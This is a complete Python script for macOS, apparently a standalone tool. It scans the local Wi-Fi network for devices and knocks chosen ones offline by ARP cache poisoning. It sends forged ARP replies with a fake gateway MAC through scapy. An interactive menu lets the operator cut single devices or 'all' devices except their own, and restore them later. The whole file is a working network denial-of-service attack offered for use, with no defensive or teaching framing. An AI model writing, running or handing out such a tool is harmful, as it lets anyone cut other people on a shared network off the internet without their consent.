#!/usr/bin/env python3
"""
wifi_controller.py - Network controller for macOS
Shows all devices on Wi-Fi, cuts selected devices (ARP poison), restores connectivity.
Requires: sudo pip3 install scapy netifaces
"""

import sys
import os
import subprocess
import time
from scapy.all import ARP, Ether, srp, send
import netifaces

# ---------- Helper Functions ----------
def get_default_interface():
    """Get default network interface (usually en0 for Wi-Fi)"""
    gws = netifaces.gateways()
    if netifaces.AF_INET in gws['default']:
        return gws['default'][netifaces.AF_INET][1]
    return "en0"

def get_my_ip_mac(iface):
    """Get own IP and MAC address on given interface"""
    try:
        ip = subprocess.check_output(f"ipconfig getifaddr {iface}", shell=True).decode().strip()
        mac = subprocess.check_output(f"ifconfig {iface} | grep ether | awk '{{print $2}}'", shell=True).decode().strip()
        return ip, mac
    except:
        return None, None

def get_gateway_ip(iface):
    """Get gateway IP address"""
    try:
        gw = subprocess.check_output(f"netstat -rn | grep default | grep {iface} | awk '{{print $2}}'", shell=True).decode().strip()
        return gw
    except:
        return None

def get_gateway_mac(gateway_ip, iface):
    """Get MAC address of gateway via ARP"""
    try:
        result = subprocess.check_output(f"arp -n {gateway_ip} | grep {gateway_ip} | awk '{{print $3}}'", shell=True).decode().strip()
        return result if result else None
    except:
        return None

def scan_devices(ip_range, iface):
    """ARP scan to find live devices"""
    arp = ARP(pdst=ip_range)
    ether = Ether(dst="ff:ff:ff:ff:ff:ff")
    packet = ether / arp
    result = srp(packet, timeout=3, iface=iface, verbose=False)[0]
    devices = []
    for sent, received in result:
        devices.append({'ip': received.psrc, 'mac': received.hwsrc})
    # Remove duplicates (by IP)
    seen = set()
    unique = []
    for d in devices:
        if d['ip'] not in seen:
            seen.add(d['ip'])
            unique.append(d)
    return unique

def cut_device(target_ip, gateway_ip, iface, count=5):
    """Disconnect a target by poisoning its ARP cache (fake gateway MAC)"""
    fake_mac = "00:00:00:00:00:00"
    arp_response = ARP(op=2, pdst=target_ip, hwdst=fake_mac, psrc=gateway_ip)
    send(arp_response, iface=iface, verbose=False, count=count)

def restore_device(target_ip, gateway_ip, gateway_mac, iface, count=5):
    """Restore connectivity by sending correct gateway MAC"""
    arp_response = ARP(op=2, pdst=target_ip, hwdst="ff:ff:ff:ff:ff:ff", psrc=gateway_ip, hwsrc=gateway_mac)
    send(arp_response, iface=iface, verbose=False, count=count)

# ---------- Main Interactive Menu ----------
def main():
    # Check for sudo
    if os.geteuid() != 0:
        print("[!] This tool requires root privileges. Run with: sudo python3 wifi_controller.py")
        sys.exit(1)

    # Setup interface
    iface = get_default_interface()
    print(f"[*] Using interface: {iface}")

    # Get network info
    my_ip, my_mac = get_my_ip_mac(iface)
    if not my_ip:
        print("[!] Could not determine your IP. Are you connected to Wi-Fi?")
        sys.exit(1)

    gateway_ip = get_gateway_ip(iface)
    if not gateway_ip:
        print("[!] Could not find gateway IP.")
        sys.exit(1)

    gateway_mac = get_gateway_mac(gateway_ip, iface)
    if not gateway_mac:
        print("[!] Could not find gateway MAC. ARP table may be empty. Trying to ping gateway first...")
        subprocess.call(f"ping -c 1 {gateway_ip}", shell=True, stdout=subprocess.DEVNULL)
        gateway_mac = get_gateway_mac(gateway_ip, iface)

    subnet = ".".join(my_ip.split(".")[:3]) + ".0/24"
    print(f"[*] Your IP: {my_ip}")
    print(f"[*] Gateway: {gateway_ip} (MAC: {gateway_mac})")
    print(f"[*] Scanning {subnet} ...")

    devices = scan_devices(subnet, iface)
    if not devices:
        print("[!] No devices found. Check network.")
        sys.exit(1)

    # Display devices
    print("\n=== Devices on your Wi-Fi ===")
    print(f"{'#':<3} {'IP Address':<16} {'MAC Address':<18} {'Hostname'}")
    print("-" * 60)
    my_index = None
    for idx, dev in enumerate(devices):
        # Try to get hostname (optional)
        hostname = ""
        try:
            hostname = subprocess.check_output(f"dig +short -x {dev['ip']}", shell=True).decode().strip()
            if hostname:
                hostname = hostname.rstrip('.')
        except:
            pass
        note = ""
        if dev['ip'] == my_ip:
            note = "<<< YOU"
            my_index = idx
        print(f"{idx+1:<3} {dev['ip']:<16} {dev['mac']:<18} {hostname or ''} {note}")

    if my_index is not None:
        print(f"\n[+] Your device is #{my_index+1}")

    # Main action loop
    cut_targets = []
    while True:
        print("\n--- Menu ---")
        print("1. Cut device(s)")
        print("2. Restore all cut devices")
        print("3. Restore specific device")
        print("4. Show current cut list")
        print("5. Exit")
        choice = input("Choose (1-5): ").strip()

        if choice == "1":
            # Cut devices
            print("\n[?] Enter numbers to CUT (comma-separated, e.g., 1,3,5)")
            print("    Or type 'all' to cut everyone except yourself.")
            sel = input("> ").strip()
            targets = []
            if sel.lower() == 'all':
                for idx, dev in enumerate(devices):
                    if dev['ip'] != my_ip and dev['ip'] != gateway_ip:
                        targets.append(dev['ip'])
            else:
                try:
                    indices = [int(x.strip()) for x in sel.split(',')]
                    for idx in indices:
                        if 1 <= idx <= len(devices):
                            ip = devices[idx-1]['ip']
                            if ip == my_ip:
                                print(f"[!] Skipping yourself (#{idx})")
                            elif ip == gateway_ip:
                                print(f"[!] Skipping gateway (#{idx})")
                            else:
                                targets.append(ip)
                        else:
                            print(f"[!] Invalid number: {idx}")
                except:
                    print("[!] Invalid input.")
                    continue

            if not targets:
                print("[!] No valid targets selected.")
                continue

            print(f"\n[*] Cutting {len(targets)} device(s)...")
            for ip in targets:
                print(f"    Disconnecting {ip}")
                cut_device(ip, gateway_ip, iface, count=5)
                if ip not in cut_targets:
                    cut_targets.append(ip)
            print("[+] Done. Devices are now disconnected. They will recover automatically after ~1-2 minutes.")
            print("    Use option 2 or 3 to restore them immediately.")

        elif choice == "2":
            # Restore all cut devices
            if not cut_targets:
                print("[!] No cut devices in memory. (You may still have cut devices not tracked)")
                print("    Use option 3 to restore by IP directly.")
                continue
            print(f"[*] Restoring {len(cut_targets)} device(s)...")
            for ip in cut_targets:
                print(f"    Restoring {ip}")
                restore_device(ip, gateway_ip, gateway_mac, iface, count=5)
            cut_targets = []
            print("[+] Done. Devices should have internet back now.")

        elif choice == "3":
            # Restore specific device by IP
            ip = input("Enter IP address to restore: ").strip()
            if not ip:
                continue
            print(f"[*] Restoring {ip}")
            restore_device(ip, gateway_ip, gateway_mac, iface, count=5)
            # Remove from cut list if present
            if ip in cut_targets:
                cut_targets.remove(ip)
            print("[+] Done.")

        elif choice == "4":
            if cut_targets:
                print("Currently cut devices (tracked):")
                for ip in cut_targets:
                    print(f"  - {ip}")
            else:
                print("No tracked cut devices.")

        elif choice == "5":
            print("[*] Exiting. Cut devices will recover automatically after ARP cache timeout.")
            print("    To restore immediately, re-run script and choose option 2 or 3.")
            break
        else:
            print("[!] Invalid choice.")

if __name__ == "__main__":
    if not sys.platform.startswith('darwin'):
        print("This script is designed for macOS.")
        sys.exit(1)
    main()